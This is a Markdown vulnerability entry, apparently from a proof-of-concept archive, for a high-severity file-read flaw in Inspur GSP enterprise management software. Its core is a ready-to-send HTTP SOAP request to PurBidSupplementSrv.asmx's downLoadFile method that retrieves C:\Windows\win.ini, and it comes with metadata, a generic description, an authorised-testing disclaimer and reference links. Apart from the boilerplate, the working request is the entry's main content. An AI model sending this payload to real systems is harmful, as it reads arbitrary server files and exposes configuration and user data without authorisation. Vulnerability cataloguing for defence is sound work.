---
title: 浪潮GSP企业管理软件 PurBidsupplementsrv.asmx 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 浪潮
product: 浪潮GSP企业管理软件
published: '2025-07-07 15:51:27'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/35f1279e-dcd6-4439-9e69-9a2789c72493
biupoc_url: https://poc.biu.life/ti/iAcyBFWNMo-De8Rt1fY5PQZuapU2W7YaTSk0GXIqySB5-p6ZJmVPkjJVhetwYk0_M-HDexPSLgDNiMlTIcX0jvXb9u6nYcWnh15q9IWQoBjH9D9fCGWhiG9HLXq2YndmQgk
references:
- https://github.com/kk12-30/2025hvv
- https://cn-sec.com/archives/4422496.html
- https://nosec.org/m/share/5891.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.gm7.org/archives/32778
- https://github.com/ibaiw/2024Hvv/blob/main/%E6%B5%AA%E6%BD%AEGS%E4%BC%81%E4%B8%9A%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6%E5%A4%9A%E5%A4%84%20.NET%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96RCE%E6%BC%8F%E6%B4%9Epoc2.md
---

# 浪潮GSP企业管理软件 PurBidsupplementsrv.asmx 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iAcyBFWNMo-De8Rt1fY5PQZuapU2W7YaTSk0GXIqySB5-p6ZJmVPkjJVhetwYk0_M-HDexPSLgDNiMlTIcX0jvXb9u6nYcWnh15q9IWQoBjH9D9fCGWhiG9HLXq2YndmQgk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：浪潮GSP企业管理软件
- **收录日期**：2025-07-07 15:51:27
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
POST /cwbase/service/cepp/PurBidSupplementSrv.asmx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://tempuri.org/downLoadFile"
Content-Length: 266

<?xml version="1.0"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
<soap:Body xmlns:m="http://tempuri.org/">
<m:downLoadFile>
<m:filePath>C:\Windows\win.ini</m:filePath>
<m:offset>0</m:offset>
</m:downLoadFile>
</soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2025/2025_浪潮gsp企业管理软件-purbidsupplementsrv-asmx-文件读取漏洞.http`](../../pocs/2025/2025_浪潮gsp企业管理软件-purbidsupplementsrv-asmx-文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/35f1279e-dcd6-4439-9e69-9a2789c72493
- https://github.com/kk12-30/2025hvv
- https://cn-sec.com/archives/4422496.html
- https://nosec.org/m/share/5891.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.gm7.org/archives/32778
- https://github.com/ibaiw/2024Hvv/blob/main/%E6%B5%AA%E6%BD%AEGS%E4%BC%81%E4%B8%9A%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6%E5%A4%9A%E5%A4%84%20.NET%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96RCE%E6%BC%8F%E6%B4%9Epoc2.md
